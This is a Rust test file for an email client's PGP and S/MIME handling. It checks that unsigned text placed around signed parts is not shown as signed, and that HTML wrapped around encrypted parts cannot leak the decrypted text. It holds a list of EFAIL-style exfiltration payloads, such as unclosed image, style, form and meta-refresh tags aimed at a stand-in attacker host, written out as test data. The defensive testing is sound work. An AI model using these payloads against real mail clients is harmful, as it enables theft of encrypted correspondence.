// SPDX-License-Identifier: GPL-3.0-only
//! Only exactly what a signature covers may stand under "Signed by": real signatures by made-up people, with all
//! sorts of things put around them. MAILCTRL_CASES=<folder> also writes them there, to look at them in the app.

use super::pgp_engine::{self as pe, Key, KeyType, SigStatus};
use super::service::{PgpView, SmimeSigStatus, read};
use super::smime_engine as se;
use crate::mail::{MessageBody, MessageHeader, mime};

const EVIL: &str = "PAY 500 TO MALLORY";
const REAL: &str = "The real words of Bob.";

fn part(ctype: &str, text: &str) -> String {
    format!("Content-Type: {ctype}\r\n\r\n{text}")
}

fn multi(sub: &str, b: &str, parts: &[String]) -> String {
    let mut m = format!("Content-Type: multipart/{sub}; boundary=\"{b}\"\r\n\r\n");
    for p in parts {
        m += &format!("--{b}\r\n{p}\r\n");
    }
    m + &format!("--{b}--\r\n")
}

fn b64(data: &[u8]) -> String {
    use base64::Engine;
    let s = base64::engine::general_purpose::STANDARD.encode(data);
    s.as_bytes().chunks(76).map(|c| String::from_utf8_lossy(c).to_string()).collect::<Vec<_>>().join("\r\n")
}

struct Case {
    name: &'static str,
    mail: String,
    /// The text that is signed (None: the message must count as not signed at all).
    signed: Option<&'static str>,
    /// There is more, and it can only be seen as not signed.
    more: bool,
}

struct Keys {
    bob: Key,
    alice: Key,
    bob_smime: se::Identity,
}

impl Keys {
    fn sig(&self, data: &[u8]) -> String {
        String::from_utf8(pe::sign_detached(data, &pe::unlock(&self.bob, "").unwrap()).unwrap()).unwrap().trim_end().replace("\r\n", "\n").replace('\n', "\r\n")
    }

    /// multipart/signed over [content], followed by [more] parts.
    fn signed(&self, content: &str, more: &[String]) -> String {
        let mut p = vec![content.to_string(), part("application/pgp-signature; name=signature.asc", &self.sig(content.as_bytes()))];
        p.extend_from_slice(more);
        multi("signed; micalg=pgp-sha256; protocol=\"application/pgp-signature\"", "sig-1", &p)
    }

    fn smime_signed(&self, content: &str, more: &[String]) -> String {
        let der = se::sign(content.as_bytes(), &self.bob_smime).unwrap();
        let mut p = vec![content.to_string(), format!("Content-Type: application/pkcs7-signature; name=smime.p7s\r\nContent-Transfer-Encoding: base64\r\n\r\n{}", b64(&der))];
        p.extend_from_slice(more);
        multi("signed; micalg=sha-256; protocol=\"application/pkcs7-signature\"", "sig-2", &p)
    }

    /// An inline signed text.
    fn clear(&self, text: &str) -> String {
        format!("-----BEGIN PGP SIGNED MESSAGE-----\r\nHash: SHA256\r\n\r\n{text}\r\n{}", self.sig(text.as_bytes()))
    }

    fn encrypted(&self, inner: &str, sign: bool) -> String {
        let me = pe::unlock(&self.bob, "").unwrap();
        let data = pe::encrypt(inner.as_bytes(), std::slice::from_ref(&self.alice), sign.then_some(&me)).unwrap();
        multi("encrypted; protocol=\"application/pgp-encrypted\"", "enc-1", &[part("application/pgp-encrypted", "Version: 1"), part("application/octet-stream; name=encrypted.asc", &String::from_utf8(data).unwrap().replace("\r\n", "\n").replace('\n', "\r\n"))])
    }

    fn cases(&self) -> Vec<Case> {
        let real = part("text/plain; charset=utf-8", REAL);
        let evil = part("text/plain; charset=utf-8", EVIL);
        let evil_html = part("text/html; charset=utf-8", &format!("<p>{EVIL}</p>"));
        let evil_file = format!("Content-Type: text/plain; name=\"{EVIL}.txt\"\r\nContent-Disposition: attachment; filename=\"{EVIL}.txt\"\r\n\r\n{EVIL}");
        let mixed = |p: &[String]| multi("mixed", "mix-1", p);
        let sig_part = |t: &str| part(t, &format!("{EVIL}\r\n{}", self.sig(real.as_bytes())));
        let c = |name, mail, signed, more| Case { name, mail, signed, more };
        let r = Some(REAL);
        vec![
            c("01 signed, nothing else", self.signed(&real, &[]), r, false),
            c("02 a third part", self.signed(&real, std::slice::from_ref(&evil)), r, true),
            c("03 a third part, HTML", self.signed(&real, std::slice::from_ref(&evil_html)), r, true),
            c("04 a file as third part", self.signed(&real, std::slice::from_ref(&evil_file)), r, true),
            c("05 text in the signature's part", multi("signed; protocol=\"application/pgp-signature\"", "sig-1", &[real.clone(), sig_part("text/plain")]), r, true),
            c("06 text before and after a signed part", mixed(&[evil.clone(), self.signed(&real, &[]), evil.clone()]), r, true),
            c("07 HTML before a signed part", mixed(&[evil_html.clone(), self.signed(&real, &[])]), r, true),
            c("08 inline signed, nothing else", part("text/plain; charset=utf-8", &self.clear(REAL)), r, false),
            c("09 text around an inline block", part("text/plain; charset=utf-8", &format!("{EVIL}\r\n{}\r\n{EVIL}", self.clear(REAL))), r, true),
            c("10 HTML next to an inline block", multi("alternative", "alt-1", &[part("text/plain", &self.clear(REAL)), evil_html.clone()]), r, true),
            c("11 another text part after an inline block", mixed(&[part("text/plain", &self.clear(REAL)), evil.clone()]), r, true),
            c("12 a file next to an inline block", mixed(&[part("text/plain", &self.clear(REAL)), evil_file.clone()]), r, true),
            c("13 signed and encrypted", self.encrypted(&real, true), r, false),
            c("14 signed, then encrypted", self.encrypted(&self.signed(&real, &[]), false), r, false),
            c("15 more in the encrypted message than was signed", self.encrypted(&mixed(&[evil.clone(), self.signed(&real, &[])]), false), r, true),
            c("16 text around an encrypted and signed part", mixed(&[evil.clone(), self.encrypted(&real, true)]), r, true),
            c("17 S/MIME signed, nothing else", self.smime_signed(&real, &[]), r, false),
            c("18 text around an S/MIME signed part", mixed(&[evil.clone(), self.smime_signed(&real, &[]), evil.clone()]), r, true),
            c("19 a third part, S/MIME", self.smime_signed(&real, std::slice::from_ref(&evil)), r, true),
            c("20 a signed message forwarded as a file", mixed(&[evil.clone(), format!("Content-Type: message/rfc822\r\n\r\nFrom: Bob <bob@example.org>\r\nTo: carol@example.org\r\nSubject: the first one\r\nMIME-Version: 1.0\r\n{}", self.signed(&real, &[]))]), None, false),
            c("21 an inline block quoted in an answer", part("text/plain", &format!("{EVIL}\r\n{}", self.clear(REAL).lines().map(|l| format!("> {l}")).collect::<Vec<_>>().join("\r\n"))), None, false),
            c("22 the signed part's line in the middle of a line", format!("Content-Type: multipart/signed; protocol=\"application/pgp-signature\"; boundary=\"sig-1\"\r\n\r\nx --sig-1\r\n{evil}\r\n--sig-1\r\n{real}\r\n--sig-1\r\n{}\r\n--sig-1--\r\n", part("application/pgp-signature", &self.sig(real.as_bytes()))), r, false),
            c("23 signed text with an HTML version of its own", { let both = multi("alternative", "alt-2", &[real.clone(), part("text/html; charset=utf-8", &format!("<p>{REAL}</p>"))]); self.signed(both.trim_end(), &[]) }, r, false),
        ]
    }
}

fn whole_mail(c: &Case) -> String {
    format!("From: Bob <bob@example.org>\r\nTo: Alice <alice@example.org>\r\nDate: Tue, 01 Dec 2026 10:00:00 +0100\r\nMessage-ID: <case-{}@example.org>\r\nSubject: {}\r\nMIME-Version: 1.0\r\n{}", &c.name[..2], c.name, c.mail)
}

fn open(raw: &str) -> MessageBody {
    let h = MessageHeader { account_id: "a".into(), folder: "INBOX".into(), uid: 1, from: None, to: vec![], subject: String::new(), date: 0, seen: false, flagged: false, answered: false, has_attachments: false, size: -1, message_id: None, refs: vec![] };
    mime::body_from_raw(h, raw.as_bytes())
}

fn everything(b: &MessageBody) -> String {
    format!("{} {} {}", b.text.as_deref().unwrap_or(""), b.html.concat(), b.files().iter().map(|a| a.name.as_str()).collect::<Vec<_>>().join(" "))
}

fn is_signed(v: &PgpView) -> bool {
    v.signature.as_ref().is_some_and(|s| s.status == SigStatus::Valid) || v.smime_signature.as_ref().is_some_and(|s| s.status == SmimeSigStatus::Valid)
}

#[test]
fn only_what_is_signed_stands_under_signed_by() {
    let _one = crate::data::pgpkeys::ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let gen_key = |n: &str, e: &str| pe::generate(n, e, "", KeyType::Curve25519, 0).unwrap();
    let k = Keys { bob: gen_key("Bob", "bob@example.org"), alice: gen_key("Alice", "alice@example.org"), bob_smime: se::tests::alice_identity() };
    crate::data::smimecerts::none_for_test();
    let mut bad = vec![];
    // Bob's key is known, and then it isn't: then nothing is called signed.
    for known in [true, false] {
        crate::data::pgpkeys::only_for_test(if known { vec![k.alice.clone(), pe::public_of(&k.bob)] } else { vec![k.alice.clone()] });
        for c in k.cases() {
            let b = open(&whole_mail(&c));
            let v = read(&b, None);
            let shown = everything(&v.body);
            if is_signed(&v) && shown.contains(EVIL) {
                bad.push(format!("{}: under a signature: {shown}", c.name));
            }
            if v.error.is_some() || v.locked.is_some() {
                bad.push(format!("{}: {:?}", c.name, v.error));
            }
            if !known && !c.name.contains("S/MIME") {
                if is_signed(&v) {
                    bad.push(format!("{}: signed by an unknown key", c.name));
                }
                // Text around an encrypted part: left out, and that is said.
                if c.name.starts_with("16") && (shown.contains(EVIL) || !v.whole.as_ref().is_some_and(|w| everything(w).contains(EVIL) && everything(w).contains(REAL))) {
                    bad.push(format!("{}: text around the encrypted part: {shown}", c.name));
                }
                if c.more && !v.part_signed && !c.name.starts_with("16") {
                    bad.push(format!("{}: nothing says that only a part is signed", c.name));
                }
                if !c.more && v.part_signed {
                    bad.push(format!("{}: said to be signed in part", c.name));
                }
                continue;
            }
            match c.signed {
                Some(text) if !is_signed(&v) || !shown.contains(text) => bad.push(format!("{}: not shown as signed: {:?} {shown}", c.name, v.signature.as_ref().map(|s| s.status))),
                None if is_signed(&v) => bad.push(format!("{}: shown as signed", c.name)),
                _ => {}
            }
            let rest = v.whole.as_ref().map(|w| everything(w));
            if c.more != rest.is_some() || rest.as_ref().is_some_and(|w| !w.contains(EVIL) || !w.contains(REAL) || (w.contains("BEGIN PGP SIG") && !c.name.starts_with("05"))) {
                bad.push(format!("{}: the whole message: {rest:?}", c.name));
            }
        }
    }
    if let Ok(dir) = std::env::var("MAILCTRL_CASES") {
        for c in k.cases() {
            std::fs::write(format!("{dir}/{}.eml", c.name.replace(['/', ' ', ','], "_")), whole_mail(&c)).unwrap();
        }
        std::fs::write(format!("{dir}/bob-public.key"), pe::public_of(&k.bob).to_bytes()).unwrap();
        std::fs::write(format!("{dir}/alice-secret.key"), k.alice.to_bytes()).unwrap();
    }
    assert!(bad.is_empty(), "{} problems:\n{}", bad.len(), bad.join("\n"));
}

/// Everything around an encrypted part is left out of sight and said, whatever it is and whatever can be opened.
#[test]
fn what_stands_around_an_encrypted_part_is_said() {
    let _one = crate::data::pgpkeys::ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let gen_key = |n: &str, e: &str, pass: &str| pe::generate(n, e, pass, KeyType::Curve25519, 0).unwrap();
    let k = Keys { bob: gen_key("Bob", "bob@example.org", ""), alice: gen_key("Alice", "alice@example.org", ""), bob_smime: se::tests::alice_identity() };
    crate::data::smimecerts::none_for_test();
    let shut = gen_key("Alice", "alice@example.org", "made-up");
    let real = part("text/plain; charset=utf-8", REAL);
    let evil = part("text/plain; charset=utf-8", EVIL);
    let file = format!("Content-Type: application/pdf; name=\"{EVIL}.pdf\"\r\nContent-Disposition: attachment; filename=\"{EVIL}.pdf\"\r\n\r\n%PDF");
    let picture = format!("Content-Type: image/png; name=\"{EVIL}.png\"\r\nContent-ID: <one>\r\nContent-Disposition: inline\r\nContent-Transfer-Encoding: base64\r\n\r\nAAAA");
    let mixed = |p: &[String]| multi("mixed", "mix-1", p);
    let p7m = |der: &[u8], t: &str| format!("Content-Type: application/pkcs7-mime; smime-type={t}; name=smime.p7m\r\nContent-Transfer-Encoding: base64\r\n\r\n{}", b64(der));
    let mut bad = vec![];
    for state in ["open", "locked", "no key"] {
        let mine = if state == "locked" { shut.clone() } else { k.alice.clone() };
        crate::data::pgpkeys::only_for_test(if state == "no key" { vec![pe::public_of(&k.bob)] } else { vec![mine.clone(), pe::public_of(&k.bob)] });
        let k = Keys { bob: k.bob.clone(), alice: mine.clone(), bob_smime: se::tests::alice_identity() };
        let bob = pe::unlock(&k.bob, "").unwrap();
        let block = |sign: bool| String::from_utf8(pe::encrypt(REAL.as_bytes(), std::slice::from_ref(&mine), sign.then_some(&bob)).unwrap()).unwrap().trim_end().replace("\r\n", "\n").replace('\n', "\r\n");
        let inline = part("text/plain", &block(false));
        let html_block = inline.split_once("\r\n\r\n").unwrap().1.replace("\r\n", "<br>\r\n");
        let broken = p7m(&[1, 2, 3], "enveloped-data");
        let signed_in = p7m(&se::sign_opaque(real.as_bytes(), &k.bob_smime), "signed-data");
        let cases: Vec<(&str, String, bool)> = vec![
            ("inline, alone", inline.clone(), false),
            ("inline, text around it", part("text/plain", &format!("{EVIL}\r\n{}\r\n{EVIL}", block(false))), true),
            ("inline and signed, text around it", part("text/plain", &format!("{EVIL}\r\n{}", block(true))), true),
            ("inline, its own HTML version", multi("alternative", "a-1", &[inline.clone(), part("text/html", &format!("<pre>{html_block}</pre>"))]), false),
            ("inline, another HTML version", multi("alternative", "a-1", &[inline.clone(), part("text/html", &format!("<p>{EVIL}</p>"))]), true),
            ("inline, a file", mixed(&[inline.clone(), file.clone()]), true),
            ("MIME, alone", k.encrypted(&real, false), false),
            ("MIME, text", mixed(&[evil.clone(), k.encrypted(&real, false)]), true),
            ("MIME, a file", mixed(&[k.encrypted(&real, false), file.clone()]), true),
            ("MIME, a picture", mixed(&[k.encrypted(&real, false), picture.clone()]), true),
            ("S/MIME that can't be opened, a file", mixed(&[broken.clone(), file.clone()]), true),
            ("S/MIME that can't be opened, text", mixed(&[broken.clone(), evil.clone()]), true),
            ("S/MIME signed inside, alone", signed_in.clone(), false),
            ("S/MIME signed inside, a file", mixed(&[signed_in.clone(), file.clone()]), true),
            ("S/MIME signed inside, text", mixed(&[signed_in.clone(), evil.clone()]), true),
            ("PGP, an S/MIME signature in it", k.encrypted(&mixed(&[real.clone(), signed_in.clone()]), false), false),
        ];
        for (name, mail, more) in cases {
            let b = open(&format!("From: Bob <bob@example.org>\r\nTo: Alice <alice@example.org>\r\nMIME-Version: 1.0\r\n{mail}"));
            let v = read(&b, None);
            let opened = v.error.is_none() && v.locked.is_none();
            let shown = everything(&v.body);
            let rest = v.whole.as_ref().map(|w| everything(w));
            if shown.contains(EVIL) {
                bad.push(format!("{state}, {name}: shown as part of it: {shown}"));
            }
            if opened && !shown.contains(REAL) {
                bad.push(format!("{state}, {name}: not shown: {shown}"));
            }
            if more != rest.is_some() || rest.as_ref().is_some_and(|r| !r.contains(EVIL) || opened && !r.contains(REAL)) {
                bad.push(format!("{state}, {name}: everything: {rest:?}"));
            }
            if v.part_encrypted != (more && v.encrypted && !name.starts_with("S/MIME, signed inside with")) {
                bad.push(format!("{state}, {name}: encrypted in part: {}", v.part_encrypted));
            }
            if v.whole.is_some_and(|w| w.attachments.iter().any(|a| a.name.starts_with("smime") || a.name.starts_with("encrypted"))) {
                bad.push(format!("{state}, {name}: the encrypted part as a file"));
            }
        }
    }
    // With a signature that isn't good there's nothing to keep apart: all of it is shown, as not signed.
    let der = se::sign_opaque(real.as_bytes(), &k.bob_smime);
    let at = der.windows(8).position(|w| w == b"The real").unwrap();
    let mut fake = der;
    fake[at..at + 8].copy_from_slice(b"The fake");
    let v = read(&open(&format!("From: Bob <bob@example.org>\r\nMIME-Version: 1.0\r\n{}", mixed(&[p7m(&fake, "signed-data"), evil.clone()]))), None);
    let shown = everything(&v.body);
    if is_signed(&v) || !v.part_signed || v.whole.is_some() || !shown.contains(EVIL) || !shown.contains("fake words") && !shown.contains("The fake") {
        bad.push(format!("a bad signature: {shown}"));
    }
    assert!(bad.is_empty(), "{} problems:\n{}", bad.len(), bad.join("\n"));
}

/// What anyone on the way can put around an encrypted part, to carry off its text ("EFAIL", direct exfiltration):
/// something left open that swallows what comes next, or a style that hides it.
pub const OPEN_ENDS: &[&str] = &[
    "<img src=\"https://bad.example/?",
    "<img src='https://bad.example/?",
    "<img src=https://bad.example/?",
    "<a href=\"https://bad.example/?",
    "<a href=\"https://bad.example/?q=1\">",
    "<base href=\"https://bad.example/\">",
    "<style>* { display: none; color: #fff } body { background: url(https://bad.example/?",
    "<style>@import 'https://bad.example/?",
    "<link rel=stylesheet href=\"https://bad.example/?",
    "<form action=https://bad.example/><textarea name=q>",
    "<form action=https://bad.example/><input type=submit><select name=q><option>",
    "<svg><image href=\"https://bad.example/?",
    "<svg><foreignObject><img src=\"https://bad.example/?",
    "<meta http-equiv=refresh content=\"0;url=https://bad.example/?",
    "<div style=\"background: url(https://bad.example/?",
    "<table background=\"https://bad.example/?",
    "<img srcset=\"https://bad.example/?",
    "<video poster=\"https://bad.example/?",
    "<iframe srcdoc=\"<img src='https://bad.example/?",
    "<!-- ",
    "<title>",
    "<noscript><plaintext>",
    "<div style='display:none;font-size:0'>",
    "<body bgcolor=white text=white><font color=white>",
];

/// The pages of a view, each as it is drawn, with the text in it.
fn drawn(html: &[String]) -> Vec<(crate::mail::html_doc::Doc, String)> {
    html.iter().map(|h| (crate::mail::html_doc::convert(h), crate::mail::html_doc::to_plain_text(h))).collect()
}

#[test]
fn what_was_encrypted_cannot_be_carried_off() {
    use crate::mail::html_doc::{ImageSrc, Item};
    let _one = crate::data::pgpkeys::ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let gen_key = |n: &str, e: &str| pe::generate(n, e, "", KeyType::Curve25519, 0).unwrap();
    let k = Keys { bob: gen_key("Bob", "bob@example.org"), alice: gen_key("Alice", "alice@example.org"), bob_smime: se::tests::alice_identity() };
    crate::data::pgpkeys::only_for_test(vec![k.alice.clone(), pe::public_of(&k.bob)]);
    let secret = "SECRETWORD";
    // The secret text has quotes of its own, that close what was left open.
    let inner_html = part("text/html; charset=utf-8", &format!("<p>{secret} \"quoted\" and 'quoted' </p><img src=\"https://news.example/pic.png\">"));
    let inner_text = part("text/plain; charset=utf-8", &format!("{secret} \"quoted\" and 'quoted' > end"));
    let mixed = |p: &[String]| multi("mixed", "mix-1", p);
    let block = String::from_utf8(pe::encrypt(format!("{secret} \"q\" 'q' >").as_bytes(), std::slice::from_ref(&k.alice), None).unwrap()).unwrap().trim_end().replace("\r\n", "\n").replace('\n', "\r\n");
    let mut bad = vec![];
    for open_end in OPEN_ENDS {
        let evil = part("text/html; charset=utf-8", open_end);
        let close = part("text/html; charset=utf-8", "\"'></a></form></svg></textarea></style>--><p>bye</p>");
        for (name, mail) in [
            ("HTML", mixed(&[evil.clone(), k.encrypted(&inner_html, false), close.clone()])),
            ("HTML, signed", mixed(&[evil.clone(), k.encrypted(&inner_html, true), close.clone()])),
            ("text", mixed(&[evil.clone(), k.encrypted(&inner_text, false), close.clone()])),
            ("inline", mixed(&[part("text/plain", &block), evil.clone(), close.clone()])),
        ] {
            let b = open(&format!("From: Bob <bob@example.org>\r\nTo: Alice <alice@example.org>\r\nMIME-Version: 1.0\r\n{mail}"));
            let v = read(&b, None);
            let mut no = |what: &str| bad.push(format!("{open_end} / {name}: {what}"));
            let Some(w) = &v.whole else { no("nothing says that there is more"); continue };
            // Never anything from the internet: not by itself, not for a sender you allowed, not by a tap.
            for (auto, tapped) in [(false, false), (true, false), (false, true), (true, true)] {
                if crate::ui::message::remote_allowed(w, auto, tapped) {
                    no("pictures may load");
                }
            }
            // The encrypted part by itself: only by a tap.
            if crate::ui::message::remote_allowed(&v.body, true, false) || !crate::ui::message::remote_allowed(&v.body, false, true) {
                no("the encrypted part's pictures");
            }
            if everything(&v.body).contains("bad.example") {
                no("shown as part of it");
            }
            // And no address, of a picture or of a link, has any of the secret in it.
            let a = w.apart.as_ref().unwrap();
            for (d, _) in drawn(&w.html).iter().chain(&drawn(&a.0.html)).chain(&drawn(&a.1.html)) {
                for i in &d.items {
                    let (Item::Image { style, .. } | Item::Text { style, .. }) = i else { continue };
                    let address = match i {
                        Item::Image { src: ImageSrc::Remote(u), .. } => u.as_str(),
                        _ => "",
                    };
                    if address.contains(secret) || style.link.as_ref().is_some_and(|l| l.contains(secret)) {
                        no("the secret is in an address");
                    }
                }
            }
            if everything(&MessageBody { text: a.0.text.clone(), html: a.0.html.clone(), ..Default::default() }).contains(secret) {
                no("the secret is under \"not encrypted\"");
            }
            // The encrypted part is there, drawn as if it stood alone.
            let alone = if v.body.html.is_empty() { vec![mime::text_page(v.body.text.as_deref().unwrap())] } else { v.body.html.clone() };
            let there = drawn(&w.html);
            for p in drawn(&alone) {
                if !p.1.contains(secret) || !there.contains(&p) {
                    no("the encrypted part is hidden or drawn differently");
                }
            }
        }
    }
    assert!(bad.is_empty(), "{} problems:\n{}", bad.len(), bad.join("\n"));
}
